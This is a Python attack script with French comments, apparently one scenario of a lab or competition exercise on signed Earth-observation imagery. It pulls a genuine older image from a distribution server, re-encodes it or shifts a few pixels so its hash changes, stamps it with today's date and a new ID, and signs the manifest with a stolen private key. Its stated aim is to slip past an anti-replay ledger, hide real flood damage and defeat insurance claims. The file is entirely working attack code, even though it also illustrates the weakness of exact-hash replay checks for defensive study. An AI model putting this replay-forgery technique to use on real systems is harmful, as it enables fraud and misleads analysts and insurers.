"""S3 - Le faux bon marche : une VRAIE image ancienne renvoyee comme celle d'aujourd'hui
(tourne sur eo-attacker). AUCUN pixel n'est retouche, donc la couche 2 (forensique) ne peut
rien voir : l'image EST authentique, elle est seulement reutilisee. Le seul rempart est la
memoire anti-rejeu de la couche 1 (ledger : identifiant + hash SHA-256 du contenu).

But de l'attaquant : cacher un degat reel. Hier le champ etait sec ; aujourd'hui il est
inonde. L'attaquant renvoie l'image propre d'hier, datee d'aujourd'hui, pour que l'analyste
ne voie jamais l'inondation (ou qu'une reclamation d'assurance soit rejetee).

Trois variantes, de plus en plus fines :
  exact      : memes octets, nouvel identifiant, re-signe avec la cle VOLEE
               -> le hash est deja au ledger -> REJECTED REPLAY_CONTENT (le rejeu exact est vu)
  recompress : re-encode l'image (PNG->PNG optimise) : visuellement identique, octets differents
               -> nouveau hash -> le rejeu exact ne voit RIEN -> accepte (l'attaquant GAGNE)
  pixel      : modifie quelques pixels (invisibles) -> nouveau hash -> accepte (l'attaquant GAGNE)

Dependances : Python 3, Pillow, numpy, cryptography.
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import io
import json
import secrets
import urllib.request
from datetime import datetime, timezone
from pathlib import Path

import numpy as np
from cryptography.hazmat.primitives import serialization
from PIL import Image

SIGNING_PREFIX = b"TSYP14-IMG-MANIFEST-v1\n"


def signing_input(manifest: dict) -> bytes:
    body = json.dumps(manifest, sort_keys=True, separators=(",", ":"), ensure_ascii=False)
    return SIGNING_PREFIX + body.encode("utf-8")


def fetch(url: str) -> bytes:
    with urllib.request.urlopen(url, timeout=8) as r:
        return r.read()


def old_genuine(upstream: str, age: int) -> tuple[np.ndarray, str]:
    """Recupere une VRAIE image deja acceptee (la age-ieme en partant de la plus recente).
    L'attaquant reutilise une image ancienne (ex. le champ sec d'hier). On evite la toute
    derniere, que le recepteur n'a peut-etre pas encore traitee."""
    listing = json.loads(fetch(upstream + "/products/"))
    pngs = sorted(e["name"] for e in listing if e.get("type") == "file"
                  and e["name"].endswith(".png") and e["name"].startswith("VHR-")
                  and "FORGED" not in e["name"])
    if len(pngs) < age:
        raise SystemExit("not enough genuine products on the distribution server")
    name = pngs[-age]
    img = Image.open(io.BytesIO(fetch(upstream + "/products/" + name))).convert("RGB")
    return np.asarray(img), name[:-4]


def tamper(arr: np.ndarray, mode: str, rng: np.random.Generator) -> bytes:
    """Renvoie les octets PNG apres la transformation choisie (hors 'exact')."""
    img = Image.fromarray(arr)
    if mode == "recompress":
        # re-encode : memes pixels (ou presque), octets de fichier differents -> autre hash
        buf = io.BytesIO(); img.save(buf, format="PNG", optimize=True)
        return buf.getvalue()
    if mode == "pixel":
        a = arr.copy()
        h, w = a.shape[:2]
        for _ in range(8):                               # 8 pixels decales de +-1 : invisible a l'oeil
            y, x = int(rng.integers(0, h)), int(rng.integers(0, w))
            a[y, x] = np.clip(a[y, x].astype(int) + rng.choice([-1, 1]), 0, 255)
        buf = io.BytesIO(); Image.fromarray(a).save(buf, format="PNG")
        return buf.getvalue()
    # exact
    buf = io.BytesIO(); img.save(buf, format="PNG"); return buf.getvalue()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--key", required=True, help="cle privee VOLEE (PEM), de S2")
    ap.add_argument("--key-id", default="eo-ground-s2-2026a")
    ap.add_argument("--upstream", default="http://192.168.56.10:8080")
    ap.add_argument("--out", default="/tmp/cheapfake")
    ap.add_argument("--mode", choices=["exact", "recompress", "pixel"], default="recompress")
    ap.add_argument("--age", type=int, default=4, help="reuse the Nth-newest genuine product")
    ap.add_argument("--sensor", default="WV-VHR")
    ap.add_argument("--lat", type=float, default=48.21)
    ap.add_argument("--lon", type=float, default=11.60)
    a = ap.parse_args()

    key = serialization.load_pem_private_key(Path(a.key).read_bytes(), password=None)
    rng = np.random.default_rng()
    arr, source_id = old_genuine(a.upstream, a.age)
    data = tamper(arr, a.mode, rng)

    now = datetime.now(timezone.utc).replace(microsecond=0)
    image_id = f"S3-{now:%Y%m%dT%H%M%S}-{a.mode.upper()}"      # NOUVEL identifiant, date du jour
    out = Path(a.out); out.mkdir(parents=True, exist_ok=True)
    (out / f"{image_id}.png").write_bytes(data)

    ts = now.strftime("%Y-%m-%dT%H:%M:%SZ")
    manifest = {
        "manifest_version": 1, "image_id": image_id, "file_name": f"{image_id}.png",
        "sha256": hashlib.sha256(data).hexdigest(), "size_bytes": len(data),
        "metadata": {"timestamp": ts, "sensor_id": a.sensor, "latitude": a.lat, "longitude": a.lon},
        "key_id": a.key_id, "nonce": secrets.token_hex(16), "signed_at": ts,
    }
    sig = key.sign(signing_input(manifest))
    (out / f"{image_id}.manifest.json").write_text(json.dumps(manifest, indent=2, ensure_ascii=False) + "\n",
                                                   encoding="utf-8")
    (out / f"{image_id}.manifest.sig").write_text(base64.b64encode(sig).decode() + "\n", encoding="ascii")
    print(f"cheap fake: reused genuine {source_id} as {image_id} (mode {a.mode}), signed with stolen key", flush=True)
    print(image_id)


if __name__ == "__main__":
    main()
